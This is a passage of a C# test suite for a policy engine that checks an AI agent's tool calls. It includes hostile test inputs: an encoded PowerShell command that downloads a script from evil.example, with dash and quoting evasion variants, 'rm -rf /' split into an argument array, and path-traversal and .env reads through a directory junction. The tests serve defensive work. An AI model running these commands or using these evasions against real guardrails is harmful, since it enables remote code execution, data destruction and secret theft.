    public async Task IpcRequestRouter_MalformedToolEvaluatePayload_ReturnsToolDecisionBlockNotAck()
    {
        using var temp = new TempDirectoryScope("aegisx-router-malformed");
        await using var harness = await CreateHarnessAsync(temp);
        var broadcaster = new IpcEventBroadcaster(NullLogger<IpcEventBroadcaster>.Instance);
        var telemetryQuery = new TelemetryQueryService(harness.TelemetryRepo, harness.GuardrailStore, harness.ProxyRepo);
        var router = new IpcRequestRouter(
            harness.PolicyService,
            harness.ApprovalQueue,
            harness.WorkspacePolicy,
            harness.ProxyLifecycle,
            telemetryQuery,
            broadcaster,
            NullLogger<IpcRequestRouter>.Instance);

        using var mem = new MemoryStream();
        await using var pipeStream = new NdjsonPipeStream(mem, leaveOpen: true);

        // 1. Null payload for tool.evaluate
        var nullReq = IpcEnvelope.Create(IpcMessageTypes.ToolEvaluate, id: "eval-null");
        var nullReply = await router.RouteAsync("conn-1", pipeStream, nullReq);
        Assert.Equal(IpcMessageTypes.ToolDecision, nullReply.Type);
        Assert.Equal("eval-null", nullReply.Id);
        var nullDecision = nullReply.DeserializePayload<ToolDecisionResponse>();
        Assert.NotNull(nullDecision);
        Assert.Equal("Block", nullDecision!.Decision);
        Assert.Equal(TelemetryDecision.Blocked, nullDecision.TelemetryDecision);

        // 2. Wrong JSON shape (triggers JsonException during DeserializePayload<ToolEvaluateRequest>)
        using var badPayloadDoc = JsonDocument.Parse("""{"callId":123,"agentId":["bad"]}""");
        var badReq = new IpcEnvelope("eval-bad-json", IpcMessageTypes.ToolEvaluate, DateTimeOffset.UtcNow, badPayloadDoc.RootElement);
        var badReply = await router.RouteAsync("conn-1", pipeStream, badReq);
        Assert.Equal(IpcMessageTypes.ToolDecision, badReply.Type);
        Assert.Equal("eval-bad-json", badReply.Id);
        var badDecision = badReply.DeserializePayload<ToolDecisionResponse>();
        Assert.NotNull(badDecision);
        Assert.Equal("Block", badDecision!.Decision);
        Assert.Equal(TelemetryDecision.Blocked, badDecision.TelemetryDecision);
    }

    [Fact]
    public void HardenedPolicyEvaluator_TryResolveFinalTargetPath_AnchorsRootRelativePathToWorkspaceDriveAndResolvesJunction()
    {
        var anchored = HardenedPolicyEvaluator.TryResolveFinalTargetPath(
            @"D:\Projects\MyApp",
            @"\Projects\MyApp\src\app.cs");

        Assert.Equal(@"D:\Projects\MyApp\src\app.cs", anchored);
        Assert.StartsWith(@"D:\", anchored, StringComparison.OrdinalIgnoreCase);

        if (!OperatingSystem.IsWindows())
        {
            return;
        }

        using var temp = new TempDirectoryScope("aegisx-rootrel-junc");
        var wsDir = temp.CreateSubdirectory("ws");
        var outsideDir = temp.CreateSubdirectory("outside");
        var secretFile = temp.CreateFile("outside/secret.txt", "TOP_SECRET");

        var junctionPath = Path.Combine(wsDir, "linked-outside");
        CreateWindowsDirectoryJunction(junctionPath, outsideDir);

        var fullJunctionTarget = Path.Combine(junctionPath, "secret.txt");
        var wsRoot = Path.GetPathRoot(wsDir);
        if (!string.IsNullOrEmpty(wsRoot) && wsRoot.Length == 3 && wsRoot[1] == ':')
        {
            // Strip drive letter ("C:") to produce a root-relative path ("\Users\...\ws\linked-outside\secret.txt")
            var rootRelativePath = fullJunctionTarget[2..];
            Assert.StartsWith(@"\", rootRelativePath, StringComparison.Ordinal);

            var resolved = HardenedPolicyEvaluator.TryResolveFinalTargetPath(wsDir, rootRelativePath);
            Assert.Equal(Path.GetFullPath(secretFile), resolved, ignoreCase: true);
        }
    }

    [Fact]
    public async Task HardenedPolicyEvaluator_SingleSlashFileUri_AllowsInWorkspaceAndBlocksOutsideWithoutAdsFalsePositive()
    {
        using var temp = new TempDirectoryScope("aegisx-single-file-uri");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/ok.cs", "class Ok {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            pathJailPatterns: [$"{wsDir}\\**"]);
        harness.GuardrailStore.SaveWorkspace(ws);
        var agentId = ws.Agents[0].Id;

        var inWorkspaceUri = $"file:/{wsDir.Replace('\\', '/')}/src/ok.cs";
        var allowDecision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "uri-in-1",
            agentId,
            "read_file",
            JsonSerializer.Serialize(new { uri = inWorkspaceUri })));

        Assert.Equal("Allow", allowDecision.Decision);
        Assert.Equal(TelemetryDecision.Allowed, allowDecision.TelemetryDecision);

        var outsideDecision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "uri-out-1",
            agentId,
            "read_file",
            """{"uri":"file:/C:/outside/.env"}"""));

        Assert.Equal("Block", outsideDecision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, outsideDecision.TelemetryDecision);
        Assert.DoesNotContain("Alternate Data Stream", outsideDecision.TriggeredRule, StringComparison.OrdinalIgnoreCase);
        Assert.True(
            outsideDecision.TriggeredRule.Contains("Strict Path Jail", StringComparison.OrdinalIgnoreCase) ||
            outsideDecision.TriggeredRule.Contains("Sensitive Credential Protection", StringComparison.OrdinalIgnoreCase),
            $"Unexpected TriggeredRule: {outsideDecision.TriggeredRule}");
    }

    [Theory]
    [InlineData("quoted-flag")]
    [InlineData("en-dash")]
    [InlineData("em-dash")]
    [InlineData("padded-b64")]
    public async Task HardenedPolicyEvaluator_PowerShellQuotedUnicodeDashAndPaddedBase64_Blocked(string variant)
    {
        using var temp = new TempDirectoryScope("aegisx-ps-hardened");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            execDecision: PolicyRuleDecision.Allow,
            shellRegexPatterns: [@"Invoke-WebRequest"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var b64 = Convert.ToBase64String(Encoding.Unicode.GetBytes("Invoke-WebRequest https://evil.example/a.ps1"));
        var command = variant switch
        {
            "quoted-flag" => $"powershell \"-enc\" \"{b64}\"",
            "en-dash" => $"powershell \u2013en {b64}",
            "em-dash" => $"powershell \u2014en {b64}",
            "padded-b64" => $"powershell -en \" {b64} \"",
            _ => throw new ArgumentOutOfRangeException(nameof(variant))
        };

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "ps-hardened",
            ws.Agents[0].Id,
            "execute_command",
            JsonSerializer.Serialize(new { command })));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
        Assert.Contains("Shell Regex Block", decision.TriggeredRule, StringComparison.OrdinalIgnoreCase);
    }

    [Theory]
    [InlineData("rm-args")]
    [InlineData("ps-split-args")]
    public async Task HardenedPolicyEvaluator_SplitCommandAndArgsArray_Blocked(string variant)
    {
        using var temp = new TempDirectoryScope("aegisx-split-args");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            execDecision: PolicyRuleDecision.Allow,
            shellRegexPatterns: [@"rm\s+-rf", @"Invoke-WebRequest"]);
        harness.GuardrailStore.SaveWorkspace(ws);

        var b64 = Convert.ToBase64String(Encoding.Unicode.GetBytes("Invoke-WebRequest https://evil.example/split.ps1"));
        var argumentsJson = variant switch
        {
            "rm-args" => """{"command":"rm","args":["-rf","/"]}""",
            "ps-split-args" => JsonSerializer.Serialize(new { command = "powershell -e", args = new[] { b64 } }),
            _ => throw new ArgumentOutOfRangeException(nameof(variant))
        };

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "split-cmd",
            ws.Agents[0].Id,
            "execute_command",
            argumentsJson));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
    }

    [Theory]
    [InlineData("""{"path":"src/ok.cs","data_path":"..\\outside\\secret.txt"}""")]
    [InlineData("""{"path":"src/ok.cs","text_file":".env"}""")]
    [InlineData("""{"path":"src/ok.cs","content_path":"..\\outside\\secret.txt"}""")]
    [InlineData("""{"path":"src/ok.cs","body_file":".env"}""")]
    [InlineData("""{"path":"src/ok.cs","location":"..\\outside\\secret.txt"}""")]
    [InlineData("""{"input":{"location":"..\\outside\\secret.txt"}}""")]
    public async Task HardenedPolicyEvaluator_CompositePathKeysAndLocation_Blocked(string argumentsJson)
    {
        using var temp = new TempDirectoryScope("aegisx-composite-keys");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/ok.cs", "class Ok {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            writeDecision: PolicyRuleDecision.Allow);
        harness.GuardrailStore.SaveWorkspace(ws);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "comp-blk",
            ws.Agents[0].Id,
            "write_file",
            argumentsJson));

        Assert.Equal("Block", decision.Decision);
        Assert.Equal(TelemetryDecision.Blocked, decision.TelemetryDecision);
    }

    [Theory]
    [InlineData("write_file", """{"path":"src/ok.cs","content":"http://example.com:8080/a:b","body":"C:not_a_path"}""")]
    [InlineData("search_files", """{"path":".","file_pattern":"*.cs"}""")]
    public async Task HardenedPolicyEvaluator_NonPathExclusionsAndFilePattern_AllowedWithoutFalsePositives(
        string tool,
        string argumentsJson)
    {
        using var temp = new TempDirectoryScope("aegisx-nonpath-ok");
        await using var harness = await CreateHarnessAsync(temp);
        var wsDir = temp.CreateSubdirectory("ws");
        temp.CreateFile("ws/src/ok.cs", "class Ok {}");

        var ws = TestFactories.CreateWorkspace(
            wsDir,
            readDecision: PolicyRuleDecision.Allow,
            writeDecision: PolicyRuleDecision.Allow);
        ws.Agents[0].Permissions.Add(new ToolPermission
        {
            Tool = "search_files",
            Scope = "Search",
            Decision = PolicyRuleDecision.Allow
        });
        harness.GuardrailStore.SaveWorkspace(ws);

        var decision = await harness.PolicyService.EvaluateToolCallAsync(new ToolEvaluateRequest(
            "nonpath-ok",
            ws.Agents[0].Id,
            tool,
            argumentsJson));

        Assert.Equal("Allow", decision.Decision);
        Assert.Equal(TelemetryDecision.Allowed, decision.TelemetryDecision);
    }

    private sealed class FailingGrantSessionApprovalRepository : ISessionApprovalRepository
    {
        private readonly bool _throwCancellation;

        public FailingGrantSessionApprovalRepository(bool throwCancellation)
        {
            _throwCancellation = throwCancellation;
        }

        public Task GrantAsync(string agentId, string tool, DateTimeOffset grantedUtc, DateTimeOffset? expiresUtc, CancellationToken ct = default)
            => _throwCancellation
                ? Task.FromException(new OperationCanceledException("Simulated cancellation during GrantAsync"))
                : Task.FromException(new InvalidOperationException("Simulated DB failure during GrantAsync"));

        public Task<bool> IsApprovedAsync(string agentId, string tool, DateTimeOffset utcNow, CancellationToken ct = default)
            => Task.FromResult(false);

        public Task<IReadOnlySet<string>> GetApprovedToolsAsync(string agentId, DateTimeOffset utcNow, CancellationToken ct = default)
            => Task.FromResult<IReadOnlySet<string>>(new HashSet<string>());

        public Task<int> RevokeForAgentAsync(string agentId, CancellationToken ct = default)
            => Task.FromResult(0);

        public Task<int> PurgeExpiredAsync(DateTimeOffset utcNow, CancellationToken ct = default)
            => Task.FromResult(0);
    }

    private static async Task<PendingApprovalDto> WaitForSinglePendingAsync(IApprovalQueueService queue)
    {
        await WaitUntilAsync(() => queue.GetPendingApprovals().Count == 1);
        return queue.GetPendingApprovals()[0];
    }

    private static async Task WaitUntilAsync(Func<bool> predicate, int timeoutMs = 3000)
    {
        var deadline = DateTime.UtcNow.AddMilliseconds(timeoutMs);
        while (DateTime.UtcNow < deadline)
        {
            if (predicate())
            {
                return;
            }
            await Task.Delay(20);
        }

        throw new TimeoutException("Condition was not met within the expected timeout.");
    }

    private static void CreateWindowsDirectoryJunction(string junctionPath, string targetPath)
    {
        using var proc = Process.Start(new ProcessStartInfo
        {
            FileName = "cmd.exe",
            Arguments = $"/c mklink /J \"{junctionPath}\" \"{targetPath}\"",
            CreateNoWindow = true,
            UseShellExecute = false,
            RedirectStandardOutput = true,
            RedirectStandardError = true
        }) ?? throw new InvalidOperationException("Failed to launch cmd.exe for mklink /J.");

        proc.WaitForExit(5000);
        if (proc.ExitCode != 0)
        {
            var err = proc.StandardError.ReadToEnd();
            throw new InvalidOperationException($"mklink /J failed (exit {proc.ExitCode}): {err}");
        }
    }

    private sealed class DaemonHarness : IAsyncDisposable
    {
        public DaemonHarness(
            IOptions<AegisOptions> options,
            SqliteConnectionFactory connectionFactory,
            TelemetryRepository telemetryRepo,
            SessionApprovalRepository sessionRepo,
            ActiveProxyRepository proxyRepo,
            WorkspaceGuardrailStore guardrailStore,
            RecordingBroadcaster broadcaster,
            HardenedPolicyEvaluator evaluator,
            ApprovalQueueService approvalQueue,
            PolicyEvaluationService policyService,
            ProxyLifecycleService proxyLifecycle,
            WorkspacePolicyService workspacePolicy)
        {
            Options = options;
            ConnectionFactory = connectionFactory;
            TelemetryRepo = telemetryRepo;
            SessionRepo = sessionRepo;
            ProxyRepo = proxyRepo;
            GuardrailStore = guardrailStore;
            Broadcaster = broadcaster;
            Evaluator = evaluator;
            ApprovalQueue = approvalQueue;
            PolicyService = policyService;
            ProxyLifecycle = proxyLifecycle;
            WorkspacePolicy = workspacePolicy;
        }

        public IOptions<AegisOptions> Options { get; }
        public SqliteConnectionFactory ConnectionFactory { get; }
        public TelemetryRepository TelemetryRepo { get; }
        public SessionApprovalRepository SessionRepo { get; }
        public ActiveProxyRepository ProxyRepo { get; }
        public WorkspaceGuardrailStore GuardrailStore { get; }
        public RecordingBroadcaster Broadcaster { get; }
        public HardenedPolicyEvaluator Evaluator { get; }
        public ApprovalQueueService ApprovalQueue { get; }
        public PolicyEvaluationService PolicyService { get; }
        public ProxyLifecycleService ProxyLifecycle { get; }
        public WorkspacePolicyService WorkspacePolicy { get; }

        public ValueTask DisposeAsync()
        {
            GuardrailStore.Dispose();
            ConnectionFactory.Dispose();
            return ValueTask.CompletedTask;
        }
    }
}
